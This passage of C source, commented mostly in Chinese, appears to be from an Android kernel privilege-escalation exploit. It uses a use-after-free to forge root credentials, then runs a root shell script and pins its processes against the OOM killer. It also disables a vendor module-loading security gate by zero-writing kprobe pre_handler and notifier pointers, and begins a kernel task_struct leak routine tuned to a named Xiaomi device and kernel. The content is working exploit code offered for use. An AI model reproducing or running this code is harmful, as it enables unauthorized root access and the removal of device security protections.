	dprintf(STDOUT_FILENO, "[root] running %s (uid=%u euid=%u)\n", g_root_script_path, (unsigned)getuid(), (unsigned)geteuid());

	/*
	 * 门禁复核：父进程已把 load_module 上的 pre_handler 零写，这里拿一段
	 * 非法模块头走一次 init_module，能进到 load_module 的格式检查就会返回
	 * ENOEXEC(8)。门禁还活着时会被拦在更早的位置，看到 EPERM(1) 就说明
	 * 零写没生效。
	 */
	{
		static const char junk[64];
		long rc;

		errno = 0;
		rc = syscall(SYS_init_module, junk, sizeof(junk), "");
		dprintf(STDOUT_FILENO,
			"[hook] gate probe init_module rc=%ld errno=%d (%s)\n",
			rc, errno,
			(rc == -1 && errno == ENOEXEC) ? "load_module reached"
						       : "check");
		log_sync();
	}

	pid_t sh = fork();
	if (sh == 0) {
		/*
		 * execve 会把 comm 重置成被执行文件的 basename（这里是 "sh"），
		 * prctl 设的名字活不过 exec，exec 之后也没法由别人代改（/proc/comm
		 * 只允许同线程组写）。所以这里不 exec：在同一个 shell 里先写
		 * /proc/$$/comm，再 source 脚本。脚本逻辑就跑在这个 shell 里，
		 * comm 全程保持 SKROOT_COMM，驱动按名字挂钩时不会漏。
		 *
		 * source 不改变 $0（仍是下面传的 g_root_script_path），脚本里
		 * dirname "$0" 之类照旧可用；代价只有脚本内的 exit/return 会直接
		 * 结束这个 shell，和原来 exec 的观感一致。
		 * sh -c 'cmd' name 中 name 会成为 $0，正好传脚本路径。
		 */
		/*
		 * here-doc 落盘用的目录，只影响这个 sh 及其子进程；目录已在提权前
		 * 由主进程以 uid=2000 建好，见 prepare_tmp_dir()。
		 */
		setenv("TMPDIR", TMP_DIR, 1);
		execl("/system/bin/sh", "sh", "-c",
		      "printf '" SKROOT_COMM "' > /proc/$$/comm 2>/dev/null; "
		      ". \"$0\"",
		      g_root_script_path, NULL);
		dprintf(STDERR_FILENO, "[root] exec %s failed errno=%d\n", g_root_script_path, errno);
		_exit(127);
	}
	if (sh > 0) {
		int status = 0;
		while (waitpid(sh, &status, 0) < 0 && errno == EINTR);
		dprintf(STDOUT_FILENO, "[root] %s exit=%d\n", g_root_script_path, WIFEXITED(status) ? WEXITSTATUS(status) : -1);
		/* 脚本结束才清 TMPDIR；清理放 atexit 会被 --daemon-exit 的父进程提前执行 */
		purge_tmp_dir(1);
		dprintf(STDOUT_FILENO, "%s\n", SKROOT_DONE_MARKER);
	}
	_exit(0);
}

/*
 * OOM 免疫。
 *
 * 常驻进程被杀 = 「页没了 + zombie 被 init 回收」，这才是死机的根因；而 lmkd
 * 的候选集合和内核 OOM killer 都会跳过 oom_score_adj == -1000 的进程。
 *
 * 把 oom_score_adj 降到 0 以下需要 CAP_SYS_RESOURCE，主进程自己是 uid 2000，
 * 写不了自己；只有已经拿到伪造 cred 的子进程（FULLCAP + SELinux permissive）
 * 能代写。所以这条命令由父进程发起、子进程执行。
 */
static int set_oom_immune(pid_t pid)
{
	char path[64];
	int fd, n;

	if (pid <= 0)
		return -1;
	snprintf(path, sizeof(path), "/proc/%d/oom_score_adj", (int)pid);
	fd = open(path, O_WRONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	n = (int)write(fd, "-1000", 5);
	close(fd);
	return n == 5 ? 0 : -1;
}

/*
 * 自己、父进程（plant 主进程）、以及 comm 前缀等于 SKROOT_COMM 的常驻者
 * （页保管者、cred child、脚本 shell）一起压到 -1000。
 *
 * 用前缀匹配而不是 strstr：全树只有我们自己的进程叫这个名字，别人 comm
 * 里碰巧带 skroot（工具、调试脚本、驱动线程）不该被我们按 -1000 钉死。
 * /proc/<pid>/comm 的内容带结尾换行，读出来先削掉再比。
 */
static void oom_immune_family(void)
{
	pid_t self = getpid(), ppid = getppid();
	int ok = 0, total = 0;
	DIR *dir;

	if (set_oom_immune(self) == 0)
		ok++;
	total++;
	/* ppid==1 说明主进程已经退了，别去动 init */
	if (ppid > 1) {
		if (set_oom_immune(ppid) == 0)
			ok++;
		total++;
	}
	dir = opendir("/proc");
	if (dir) {
		struct dirent *de;
		while ((de = readdir(dir))) {
			char path[64], comm[32];
			pid_t pid = (pid_t)atoi(de->d_name);
			int fd, n;

			/* ppid 上面已经单独写过，别重复计数 */
			if (pid <= 0 || pid == self || pid == ppid)
				continue;
			snprintf(path, sizeof(path), "/proc/%d/comm", (int)pid);
			fd = open(path, O_RDONLY | O_CLOEXEC);
			if (fd < 0)
				continue;
			n = (int)read(fd, comm, sizeof(comm) - 1);
			close(fd);
			if (n <= 0)
				continue;
			if (comm[n - 1] == '\n')
				n--;
			comm[n] = 0;
			if (strncmp(comm, SKROOT_COMM, sizeof(SKROOT_COMM) - 1))
				continue;
			total++;
			if (set_oom_immune(pid) == 0)
				ok++;
		}
		closedir(dir);
	}
	dprintf(STDOUT_FILENO, "[oom] immune ok=%d/%d self=%d ppid=%d\n",
		ok, total, (int)self, (int)ppid);
	log_sync();
}

/* 父进程侧：请求子进程执行一次 OOM 免疫。页没被钉住时不要发，子进程的 cred
 * 可能已经是悬空的，多一次系统调用就多一次踩雷。 */
static void request_oom_immune(void)
{
	unsigned char cmd = 0xCC;
	ssize_t n;

	if (!g_hold_for_cred || g_wake[1] < 0)
		return;
	do {
		n = write(g_wake[1], &cmd, 1);
	} while (n < 0 && errno == EINTR);
}

static void cred_child(void)
{
	sigset_t block;
	setpgid(0, 0);
	rename_self_comm();
	sigfillset(&block);
	sigprocmask(SIG_BLOCK, &block, NULL);
	if (g_wake[1] >= 0)
		close(g_wake[1]);
	if (g_report[0] >= 0)
		close(g_report[0]);
	g_wake[1] = g_report[0] = -1;
	dprintf(STDOUT_FILENO, "[child-cred] waiting pid=%d\n", getpid());
	/*
	 * Lock the whole address space. The forged cred lives in a reclaimed page
	 * that this process borrowed from the parent; without MCL_CURRENT the page
	 * can be reclaimed under us and the cred read back as the original uid
	 * (that is exactly the "[cred] installed" followed by "Uid: 2000" symptom).
	 * MCL_FUTURE keeps pages allocated later (fork, heap growth) locked too.
	 */
	if (mlockall(MCL_CURRENT | MCL_FUTURE))
		dprintf(STDOUT_FILENO, "[child-cred] warn: mlockall errno=%d\n", errno);
	unsigned long nloop = 0;
	for (;;) {
		unsigned uid, euid, gid, egid;
		unsigned char go;
		char msg[512];
		ssize_t rn;
		/* Blocking read, as in the reference implementation: the child stays
		 * asleep unless the parent actually talks to it, which keeps the page
		 * reclaim race undisturbed. A read failure means the parent closed the
		 * pipe, i.e. it retired after handing the pages over. */
		rn = read(g_wake[0], &go, 1);
		nloop++;
		if (rn != 1) {
			int rerr = errno;
			/*
			 * 诊断：child 静默消失时，这里是唯一能看到「到底读到了什么」的
			 * 位置。rn==0 是父端关了管道（之后会在这里空转），rn<0 才是错误。
			 * 头 3 次和每 1024 次打一行，空转时不至于把串口刷爆。
			 */
			if (nloop <= 3 || (nloop & 0x3ffu) == 0)
				dprintf(STDOUT_FILENO,
					"[child-cred] wake read=%zd errno=%d try=%lu daemon=%d fds=%d/%d\n",
					rn, rerr, nloop, g_daemon_mode,
					g_wake[0], g_report[1]);
			if (g_daemon_mode) {
				/*
				 * Detach and then do nothing at all -- this is the reference
				 * shape (PC uaf_plant.c:1471-1487).
				 *
				 * This task's ->cred points into the reclaimed page, and it is
				 * the only thing that must never stop running. It therefore
				 * must not execute anything else either: every syscall, fork or
				 * page fault it performs is one more chance for the kernel to
				 * touch a page that has since been reused. The script runner
				 * runs in its own process (forked below), so after this point
				 * the only thing left here is pause().
				 */
				dprintf(STDOUT_FILENO,
					"[child-cred] daemon mode: holding pages\n");
				log_sync();
				setsid();
				close(STDIN_FILENO);
				close(STDOUT_FILENO);
				close(STDERR_FILENO);
				open("/dev/null", O_RDONLY);
				open("/dev/null", O_WRONLY);
				open("/dev/null", O_WRONLY);
				for (;;)
					pause();
			}
			continue;
		}
		/*
		 * 诊断：把收到的命令字节打出来。0xAA 的 close(g_report[1]) 会让父进程
		 * 之后只能读到 EOF，而 child 自己转入 pause() 仍然活着 —— 那条路径原本
		 * 在日志里只有一句 entering daemon mode，容易和「child 静默退出」混淆。
		 */
		dprintf(STDOUT_FILENO, "[child-cred] cmd=%#x try=%lu\n", go, nloop);
		if (go == 0xAA) {
			/* Daemon command: the exploit is done. Release the script runner,
			 * acknowledge, drop the pipes, and keep looping until the parent
			 * closes its ends. */
			dprintf(STDOUT_FILENO, "[child-cred] entering daemon mode\n");
			log_sync();
			const char *ack = "daemon\n";
			(void)write(g_report[1], ack, strlen(ack));
			if (g_script_trig[1] >= 0) {
				char go_script = 'R';
				(void)write(g_script_trig[1], &go_script, 1);
				close(g_script_trig[1]);
				g_script_trig[1] = -1;
			}
			close(g_wake[0]);
			close(g_report[1]);
			g_daemon_mode = 1;
			continue;
		}
		if (go == 0xBB) {
			/*
			 * 父进程在失败路径上要退出（missed page 且没有任何页被钉住、
			 * 没有 leaked zombie）。此时本进程的 cred 还是真的，
			 * 可以安全退出，别把自己留下当孤儿进程。
			 */
			dprintf(STDOUT_FILENO, "[child-cred] retire pid=%d\n",
				(int)getpid());
			log_sync();
			disarm();
			_exit(0);
		}
		if (go == 0xCC) {
			/* 父进程要求上 OOM 免疫。此时本进程 euid==0（FULLCAP），
			 * 由它替主进程和页保管者写 /proc/<pid>/oom_score_adj。
			 * 不回 g_report：那条管道只跑 uid 应答，多一条会干扰解析。 */
			oom_immune_family();
			continue;
		}
		if (go == 0xDD) {
			/*
			 * 父进程已确认 root，要求拆 load_module 上的厂商 kprobe 以及
			 * module_notify_list 上的厂商 notifier。
			 * 四个地址只来自 profile（analyzer 从内核镜像取链接地址），
			 * 这里加运行期 slide；值 0 表示 profile 没给，交给 lmg_find 判。
			 * 结构体偏移同样来自 profile（BTF），是裸偏移，不要 slide。
			 * 只算槽位并回报，零写由父进程的 one_uaf() 完成（写内核内存
			 * 不需要 root，但本进程没有 UAF 现场）。
			 * 不回 uid 应答，父进程用专用解析读这一行。
			 */
			struct lmg_result r;
			struct lmg_targets t;
			struct lmg_layout lay;
			uint64_t lm = KO_LOAD_MODULE_LINK;
			uint64_t kt = KO_KPROBE_TABLE_LINK;
			uint64_t ml = KO_MODULE_NOTIFY_LIST_LINK;
			uint64_t tn = KO_TRACE_MODULE_NOTIFY_LINK;

			if (lm)
				lm = slide_addr(lm);
			if (kt)
				kt = slide_addr(kt);
			if (ml)
				ml = slide_addr(ml);
			if (tn)
				tn = slide_addr(tn);

			t.load_module = lm;
			t.kprobe_table = kt;
			t.module_notify_list = ml;
			t.trace_module_notify = tn;

			lay.kprobe.addr_off = KO_KPROBE_ADDR_OFF;
			lay.kprobe.list_off = KO_KPROBE_LIST_OFF;
			lay.kprobe.pre_off  = KO_KPROBE_PRE_OFF;
			lay.notify_head_off = KO_NOTIFY_HEAD_OFF;
			lay.notifier_next_off = KO_NOTIFIER_NEXT_OFF;

			(void)lmg_find(&r, t, lay);
			snprintf(msg, sizeof(msg),
				 "hook n=%d err=%d t=%#" PRIx64 ",%#" PRIx64
				 ",%#" PRIx64 ",%#" PRIx64 ",%#" PRIx64 ",%#" PRIx64
				 ",%#" PRIx64 ",%#" PRIx64
				 " q=%d a=%#" PRIx64 ",%#" PRIx64
				 " v=%#" PRIx64 ",%#" PRIx64 "\n",
				 r.n, r.err,
				 r.slots[0], r.slots[1], r.slots[2], r.slots[3],
				 r.slots[4], r.slots[5], r.slots[6], r.slots[7],
				 r.n_notify, r.notify_slots[0], r.notify_slots[1],
				 r.notify_next_vals[0], r.notify_next_vals[1]);
			if (write(g_report[1], msg, strlen(msg)) < 0)
				dprintf(STDOUT_FILENO, "[hook] report errno=%d\n", errno);
			/* kread 私有实例建在本进程（0xDD 子进程），父进程那边是空操作：
			 * 扫完立刻销毁，别把 buffer_size_kb/tracing_on 和可能残留的
			 * sk98260<N> 事件留到重启。下次 0xDD（复核）会按需重建。 */
			kread_teardown();
			continue;
		}
		uid = getuid();
		euid = geteuid();
		gid = getgid();
		egid = getegid();
		snprintf(msg, sizeof(msg), "uid=%u euid=%u gid=%u egid=%u\n",
			 uid, euid, gid, egid);
		if (write(g_report[1], msg, strlen(msg)) < 0)
			dprintf(STDOUT_FILENO, "[child-cred] answer errno=%d\n", errno);
		dprintf(STDOUT_FILENO, "[child-cred] %s", msg);
		/*
		 * Root confirmed: fork the one-shot script runner (PC uaf_plant.c:1516-1525).
		 *
		 * Always fork here, --daemon-exit or not. The daemon branch above only
		 * parks; the runner has to be a separate task so that the task carrying
		 * the forged cred never runs anything beyond pause(). This fork happens
		 * while the parent is still alive, so the runner inherits the terminal
		 * on fd 1 / fd 2 and the script output is visible.
		 *
		 * The forked runner gets a *copy* of the cred from prepare_creds(), i.e.
		 * a real cred_jar object, so it can exec the script safely.
		 */
		if (uid == 0 && euid == 0 && !g_runner_forked) {
			if (pipe(g_script_trig) == 0) {
				pid_t rd = fork();
				if (rd == 0) {
					close(g_script_trig[1]);
					setpgid(0, 0);
					root_script_runner(g_script_trig[0]);
					_exit(0);
				}
				close(g_script_trig[0]);
				g_script_trig[0] = -1;
				g_runner_forked = 1;
				dprintf(STDOUT_FILENO,
					"[child-cred] script runner forked pid=%d\n",
					(int)rd);
			} else {
				dprintf(STDOUT_FILENO,
					"[child-cred] script trigger pipe failed errno=%d\n",
					errno);
			}
		}
	}
}

static void log_proc_uid(pid_t pid)
{
	char path[64];
	char line[160];
	FILE *file;
	snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
	file = fopen(path, "r");
	if (!file)
		return;
	while (fgets(line, sizeof(line), file)) {
		if (!strncmp(line, "Uid:", 4) || !strncmp(line, "CapEff:", 7) ||
		    !strncmp(line, "State:", 6))
			dprintf(STDOUT_FILENO, "[cred] proc %s", line);
	}
	fclose(file);
}

/*
 * 只读探针：看 child 退出没有、退出码是多少。
 *
 * 不用 waitpid() 真 reap —— 后面 2382/2457/2547 三处靠 kill(pid, 0) 判存活，
 * 一旦 reap 掉就变 ESRCH，会误走 "child gone / giving up" 分支，那是改逻辑而不是
 * 加日志。WNOWAIT 让 child 保持 zombie，状态可见但 pid 仍然有效。
 * WNOHANG 保证不阻塞：child 没退就立刻返回，不会把提权流程卡在这里。
 */
static void peek_child_status(pid_t pid, const char *tag)
{
	siginfo_t si = { 0 };
	int rc;

	if (pid <= 0)
		return;
	rc = waitid(P_PID, (id_t)pid, &si, WEXITED | WNOHANG | WNOWAIT);
	if (rc != 0) {
		dprintf(STDOUT_FILENO, "[cred] %s waitid errno=%d\n", tag, errno);
		return;
	}
	if (si.si_pid != pid) {
		dprintf(STDOUT_FILENO, "[cred] %s child %d still running\n",
			tag, pid);
		return;
	}
	/*
	 * code 一起打：CLD_EXITED(status=0) 只说明「正常退出」，区分不了是走了
	 * 0xBB 的 retire，还是 main 返回，还是别的正常路径；配合 child 侧的
	 * cmd= 日志才能对上。
	 */
	if (si.si_code == CLD_EXITED)
		dprintf(STDOUT_FILENO,
			"[cred] %s child %d exited status=%d code=%d\n",
			tag, pid, si.si_status, si.si_code);
	else
		dprintf(STDOUT_FILENO,
			"[cred] %s child %d killed sig=%d code=%d\n",
			tag, pid, si.si_status, si.si_code);
}

/*
 * 子进程回的是一整行 "uid=%u euid=%u gid=%u egid=%u"。
 * cred+8 的零写要靠 gid 复核（split 布局那里 cred+8 是 gid/suid，不是 uid），
 * 所以把四个字段一起解出来；不需要的输出指针传 NULL。
 */
static int ask_child_full(unsigned *uid, unsigned *euid, unsigned *gid, unsigned *egid)
{
	char buf[80];
	struct pollfd pfd;
	unsigned char go = 1;
	unsigned u = 0, e = 0, g = 0, eg = 0;
	ssize_t n;
	if (kill(g_cred_child_pid, 0) != 0) {
		dprintf(STDOUT_FILENO, "[cred] child %d is dead errno=%d\n",
			g_cred_child_pid, errno);
		peek_child_status(g_cred_child_pid, "dead");
		log_proc_uid(g_cred_child_pid);
		return -1;
	}
	/*
	 * 诊断：先清掉 report 里的残留，并统计清掉了多少。
	 * child 一旦走过 0xAA 分支就会 close(g_report[1])，之后父进程读到的只有
	 * EOF；如果它在此之前还写过 "daemon\n"，就会被这段 drain 吃掉 —— 看到
	 * "drained N stale byte(s)" 就说明这条路径发生过。
	 */
	{
		size_t drained = 0;
		ssize_t dn;
		fcntl(g_report[0], F_SETFL, O_NONBLOCK);
		while ((dn = read(g_report[0], buf, sizeof(buf))) > 0)
			drained += (size_t)dn;
		fcntl(g_report[0], F_SETFL, 0);
		if (drained)
			dprintf(STDOUT_FILENO,
				"[cred] drained %zu stale byte(s) before ask\n",
				drained);
	}
	dprintf(STDOUT_FILENO, "[cred] ask child %d wake=%d report=%d\n",
		g_cred_child_pid, g_wake[1], g_report[0]);
	if (write(g_wake[1], &go, 1) != 1) {
		int werr = errno;
		dprintf(STDOUT_FILENO, "[cred] ask write errno=%d\n", werr);
		peek_child_status(g_cred_child_pid, "wfail");
		log_proc_uid(g_cred_child_pid);
		return -1;
	}
	pfd.fd = g_report[0];
	pfd.events = POLLIN;
	if (poll(&pfd, 1, 2000) <= 0) {
		dprintf(STDOUT_FILENO, "[cred] child %d stayed silent\n",
			g_cred_child_pid);
		peek_child_status(g_cred_child_pid, "silent");
		log_proc_uid(g_cred_child_pid);
		return -1;
	}
	n = read(g_report[0], buf, sizeof(buf) - 1);
	if (n < 0) {
		dprintf(STDOUT_FILENO, "[cred] answer read errno=%d\n", errno);
		peek_child_status(g_cred_child_pid, "read-err");
		return -1;
	}
	if (n == 0) {
		/*
		 * n==0 是 EOF，不是读失败：写端 g_report[1] 已经关闭，说明
		 * child 已经退出。原来这种情况 buf 为空串，日志只剩空白的
		 * "[cred] answer "，无法区分 EOF 和格式不匹配。
		 */
		dprintf(STDOUT_FILENO,
			"[cred] answer EOF (pipe closed, n=0)\n");
		peek_child_status(g_cred_child_pid, "eof");
		log_proc_uid(g_cred_child_pid);
		return -1;
	}
	buf[n] = 0;
	dprintf(STDOUT_FILENO, "[cred] answer n=%zd\n", n);
	dprintf(STDOUT_FILENO, "[cred] answer %s", buf);
	if (sscanf(buf, "uid=%u euid=%u gid=%u egid=%u", &u, &e, &g, &eg) != 4)
		return -1;
	if (uid)
		*uid = u;
	if (euid)
		*euid = e;
	if (gid)
		*gid = g;
	if (egid)
		*egid = eg;
	return 0;
}

static int ask_child(unsigned *uid, unsigned *euid)
{
	return ask_child_full(uid, euid, NULL, NULL);
}

/*
 * 0xDD：让 euid=0 的 cred child 去 kprobe_table 里找 load_module 上的探针，
 * 再去 module_notify_list 上找 trace_module_notify 锚点，回一行槽位地址
 * （pre_handler 和 notifier next）。这一步只读，不动内核。
 * 走 g_report 但不回 uid 行，所以单独解析，不能复用 ask_child_full()。
 */
static int ask_hook_slots(struct lmg_result *r)
{
	char buf[512];
	struct pollfd pfd;
	unsigned char go = 0xDD;
	unsigned long long t[LMG_MAX_SLOTS] = { 0 };
	unsigned long long a[LMG_MAX_NOTIFY] = { 0 };
	unsigned long long w[LMG_MAX_NOTIFY] = { 0 };
	int n = 0, err = 0, mn = 0, i;
	ssize_t got;

	memset(r, 0, sizeof(*r));
	if (!g_hold_for_cred || g_cred_child_pid <= 0 ||
	    g_wake[1] < 0 || g_report[0] < 0)
		return -1;
	if (kill(g_cred_child_pid, 0) != 0) {
		dprintf(STDOUT_FILENO, "[hook] child %d is dead errno=%d\n",
			g_cred_child_pid, errno);
		return -1;
	}
	fcntl(g_report[0], F_SETFL, O_NONBLOCK);
	while (read(g_report[0], buf, sizeof(buf)) > 0)
		;
	fcntl(g_report[0], F_SETFL, 0);
	if (write(g_wake[1], &go, 1) != 1) {
		dprintf(STDOUT_FILENO, "[hook] ask write errno=%d\n", errno);
		return -1;
	}
	pfd.fd = g_report[0];
	pfd.events = POLLIN;
	/* 一次桶 + 聚合链要跑 5~10 次 kread，每次一个 finit_module 触发；
	 * 正常 100ms 内回来，30s 只是兜底。 */
	if (poll(&pfd, 1, 30000) <= 0) {
		dprintf(STDOUT_FILENO, "[hook] child %d stayed silent\n",
			g_cred_child_pid);
		return -1;
	}
	got = read(g_report[0], buf, sizeof(buf) - 1);
	if (got <= 0) {
		dprintf(STDOUT_FILENO, "[hook] answer read errno=%d n=%zd\n",
			errno, got);
		return -1;
	}
	buf[got] = 0;
	if (sscanf(buf,
		   "hook n=%d err=%d t=%llx,%llx,%llx,%llx,%llx,%llx,%llx,%llx"
		   " q=%d a=%llx,%llx v=%llx,%llx",
		   &n, &err, &t[0], &t[1], &t[2], &t[3],
		   &t[4], &t[5], &t[6], &t[7],
		   &mn, &a[0], &a[1], &w[0], &w[1]) < 2) {
		dprintf(STDOUT_FILENO, "[hook] bad answer '%s'\n", buf);
		return -1;
	}
	if (n < 0 || n > LMG_MAX_SLOTS) {
		dprintf(STDOUT_FILENO, "[hook] bad slot count %d\n", n);
		n = 0;
	}
	if (mn < 0 || mn > LMG_MAX_NOTIFY) {
		dprintf(STDOUT_FILENO, "[hook] bad notify count %d\n", mn);
		mn = 0;
	}
	r->n = n;
	r->err = err;
	r->n_notify = mn;
	for (i = 0; i < n; i++)
		r->slots[i] = (uint64_t)t[i];
	for (i = 0; i < mn; i++) {
		r->notify_slots[i] = (uint64_t)a[i];
		r->notify_next_vals[i] = (uint64_t)w[i];
	}
	return 0;
}

/* is_module_loaded()/has_hooks_defend() 定义在文件后半段（vr 检测那节），
 * 这里先声明：root 落地后要先确认 hooks_defend 在，才去拆 kprobe。 */
static int has_hooks_defend(void);

/*
 * root 落地后、放脚本（insmod）之前调用：把 load_module 上厂商 kprobe 的
 * pre_handler 置 0，并把 module_notify_list 在 trace_module_notify 处截断。
 * 只改回调指针和 next，不 unregister，kprobe 本体、断点、notifier 节点都保留，
 * 所以之后模块加载不会再被它们拦。
 * 两组互相独立：一组没有目标不影响另一组；失败只打日志，不阻塞后面 insmod。
 */
static void kill_load_module_gate(void)
{
	struct lmg_result r, v;
	const char *off;
	int i, notify_ok = 1;

	off = getenv("SK98260_HOOK");
	if (off && !strcmp(off, "0")) {
		dprintf(STDOUT_FILENO, "[hook] disabled by SK98260_HOOK=0\n");
		return;
	}
	/*
	 * 门禁由 hooks_defend 提供：模块不在就没有可拆的东西，直接跳过，
	 * 省掉一轮 UAF。检测先于任何写操作 —— 先确认再动手。
	 */
	if (!has_hooks_defend()) {
		dprintf(STDOUT_FILENO,
			"[hook] hooks_defend not loaded, skip gate tear-down\n");
		return;
	}
	dprintf(STDOUT_FILENO,
		"[hook] hooks_defend present, scanning load_module/module_notify_list\n");
	if (ask_hook_slots(&r)) {
		dprintf(STDOUT_FILENO, "[hook] skip: no answer from child\n");
		return;
	}
	if (!r.n && !r.n_notify) {
		const char *why = r.err == LMG_E_SYMS
			? "profile 缺 KO_*_LINK 或偏移非法"
			: r.err == LMG_E_NONE ? "两条链上都没找到目标"
			: r.err == LMG_E_READ ? "kread 失败"
			: "unknown";

		dprintf(STDOUT_FILENO,
			"[hook] gate not found (err=%d n=%d notify=%d: %s)\n",
			r.err, r.n, r.n_notify, why);
		return;
	}

	if (r.n) {
		int cleared = 0;

		dprintf(STDOUT_FILENO, "[hook] %d pre_handler slot(s) to clear\n", r.n);
		for (i = 0; i < r.n; i++) {
			int ok = 0;

			for (int attempt = 0; attempt < 3 && !ok; attempt++) {
				g_plant_cred = 0;	/* one_uaf 的零写模式 */
				if (one_uaf(r.slots[i]) == 0)
					ok = 1;
			}
			dprintf(STDOUT_FILENO, "[hook] slot[%d]=%#" PRIx64 " zero=%s\n",
				i, r.slots[i], ok ? "ok" : "FAILED");
			cleared += ok;
		}
		if (cleared != r.n)
			return;
	}

	for (i = 0; i < r.n_notify; i++) {
		int ok = 0;

		/* 锚点本来就是链尾时，零写 next 不会摘掉任何东西 */
		if (!r.notify_next_vals[i])
			dprintf(STDOUT_FILENO,
				"[hook] notify[%d]=%#" PRIx64
				" next already NULL, anchor may be tail\n",
				i, r.notify_slots[i]);
		for (int attempt = 0; attempt < 3 && !ok; attempt++) {
			g_plant_cred = 0;
			if (one_uaf(r.notify_slots[i]) == 0)
				ok = 1;
		}
		dprintf(STDOUT_FILENO, "[hook] notify[%d]=%#" PRIx64 " zero=%s\n",
			i, r.notify_slots[i], ok ? "ok" : "FAILED");
		if (!ok)
			notify_ok = 0;
	}
	if (!notify_ok)
		return;

	/* 复核：两条链上都不再有非零 pre_handler / next 才算拆掉。
	 * kprobe 侧看 v.n，notifier 侧看 v.notify_next_vals。 */
	if (!ask_hook_slots(&v)) {
		int dead = (v.n == 0);

		for (i = 0; i < v.n_notify; i++)
			if (v.notify_next_vals[i] != 0)
				dead = 0;
		dprintf(STDOUT_FILENO,
			"[hook] verify n=%d notify=%d err=%d -> %s\n",
			v.n, v.n_notify, v.err,
			dead ? "gate dead" : "STILL ARMED");
	}
}

/*
 * Fixed-size frequency table used only for the failure diagnostics below.
 * Small on purpose: the point is to show the handful of dominant sizes /
 * call sites in the capture window, not to be a real histogram.
 */
struct freq {
	uint64_t key;
	uint32_t n;
};

static void freq_add(struct freq *table, int cap, int *used, uint64_t key)
{
	int i, min;
	for (i = 0; i < *used; i++) {
		if (table[i].key == key) {
			table[i].n++;
			return;
		}
	}
	if (*used < cap) {
		table[*used].key = key;
		table[*used].n = 1;
		(*used)++;
		return;
	}
	min = 0;
	for (i = 1; i < cap; i++)
		if (table[i].n < table[min].n)
			min = i;
	table[min].key = key;
	table[min].n = 1;
}

static void freq_dump(const char *tag, const struct freq *table, int used)
{
	int i;
	dprintf(STDOUT_FILENO, "[task] %s=", tag);
	if (!used)
		dprintf(STDOUT_FILENO, "none");
	for (i = 0; i < used; i++)
		dprintf(STDOUT_FILENO, "%s%#" PRIx64 ":%u", i ? " " : "",
			table[i].key, table[i].n);
	dprintf(STDOUT_FILENO, "\n");
}

/*
 * Locate the task_struct that fork() just allocated.
 *
 * Two keys, in this order:
 *   1. call_site == copy_process+0x140 (profile task_alloc_link). The kmem
 *      tracepoint records _RET_IP_, which for the fork path is the return
 *      address of the kmem_cache_alloc_node() call in copy_process -- a
 *      constant per kernel build and *independent of the slab object size*.
 *   2. bytes_req == sizeof(struct task_struct) -- the historical key, kept
 *      for profiles that predate task_alloc_link (blob < v3).
 *
 * Key 1 exists because on Xiaomi 6.6.118 the size key returned
 * "[task] hits=0 foreign=0": not "wrong pid", but no size match at all.
 * Matching on the call site removes the size assumption entirely.
 */
/* task_struct 缓存的实际尺寸不等于 BTF 里的 sizeof(struct task_struct)。
 *
 * kernel/fork.c:
 *   task_struct_cachep = kmem_cache_create_usercopy("task_struct",
 *           arch_task_struct_size, align,      // align = 0x40
 *           SLAB_PANIC|SLAB_ACCOUNT, useroffset, usersize, NULL);
 *
 * arch_task_struct_size 是 .data 里的运行时变量，本机（红米 K90 至尊
 * 6.6.118-g0908354dac1b / warsaw）地址 0xffffffc08211ae08，镜像初值 0。
 * 实测它只有两个写入点（反汇编 fork_init 段得到，均已核对）：
 *   0xffffffc081d004f4  mov w9,#0x12c0 ; str w9,[x8,#0xe08]      ; 默认值
 *   0xffffffc081d00468  add w8,w8,w9 (w9=0x12c0) ; str w8,[x8]   ; 厂商扩展
 * 后者先用 `cmp x0,#0x400 ; b.ls` 限定追加量上限；超限直接返回 -ENOENT，
 * 不落变量。⇒ object_size = 0x12c0 + extra，extra ∈ [0, 0x400]。
 *
 * 所以 BTF 的 4800 只是 object_size 的下界，slab 记录里的
 *   bytes_req   = s->object_size ∈ [4800, 4800+0x400]
 *   bytes_alloc = ALIGN(object_size, 0x40) 同样落在该窗口内。
 * 用 == TASK_STRUCT_SIZE 精确匹配，在带厂商扩展的内核上会 hits=0。
 *
 * 窗口是安全的：kmalloc 桶里 4096 与 8192 之间没有其它尺寸，fork 期间
 * 也不会有别的专用缓存的 object_size 落在 4800..5824。
 */
#define TASK_VENDOR_EXTRA_MAX 0x400U

static int task_size_in_window(uint64_t v)
{
	if (!TASK_STRUCT_SIZE)
		return 0;
	return v >= TASK_STRUCT_SIZE &&
	       v <= (uint64_t)TASK_STRUCT_SIZE + TASK_VENDOR_EXTRA_MAX;
}

/*
 * 6.13+（含 6.18）的 kmem_cache_alloc 记录在 ptr 与 bytes_req 之间插入了
 * 一个 __data_loc char[] name 字段，落在记录 +0x18：低 16 位是字符串相对
 * 记录起点（struct trace_entry）的偏移，高 16 位是长度（含结尾 NUL）。
 * 实测 6.18 的 trace_event_raw_event_kmem_cache_alloc：
 *   str w8, [x0,#0x18]  ; w8 = (len << 16) | 0x3d
 *   add x22, x0, #0x3d  ; 字符串写在记录 +0x3d
 *   str x8, [x0,#0x20]  ; bytes_req  = s->object_size
 *   stp x8, x9, [x0,#0x28] ; bytes_alloc = s->size, gfp_flags
 * 注意 +0x1c 是填充，u64 读取时高 32 位是脏数据，len 必须再掩 16 位。
 * 参数 rec 指向 call_site（记录 +0x08），故字符串在 rec - 8 + off。
 * 返回 8 表示命中：bytes_req / bytes_alloc 需整体后移 8 字节。
 */
static int rec_has_name_field(const uint8_t *rec, size_t avail)
{
	uint64_t v;
	size_t off, len, k;

	if (avail < 24)
		return 0;
	memcpy(&v, rec + 16, sizeof(v));
	off = (size_t)(v & 0xFFFF);
	len = (size_t)((v >> 16) & 0xFFFF);
	/* off 必须落在固定字段之后；len 是 cache 名长度 + 1 */
	if (!v || len < 2 || len > 64 || off < 0x20 || off > 0x100)
		return 0;
	off -= 8;			/* 记录起点相对 call_site 的偏移 */
	if (off + len > avail)
		return 0;
	for (k = 0; k + 1 < len; k++)
		if (rec[off + k] < 0x20 || rec[off + k] > 0x7E)
			return 0;
	return rec[off + len - 1] == 0 ? 8 : 0;
}

static int leak_task(void)
{
	uint8_t *buf;
	int hits = 0, by_size = 0, by_site = 0, foreign = 0, other = 0;
	size_t scanned = 0;
	int ncpu = cpu_count();
	uint64_t want_site = TASK_ALLOC_LINK ? slide_addr(TASK_ALLOC_LINK) : 0;
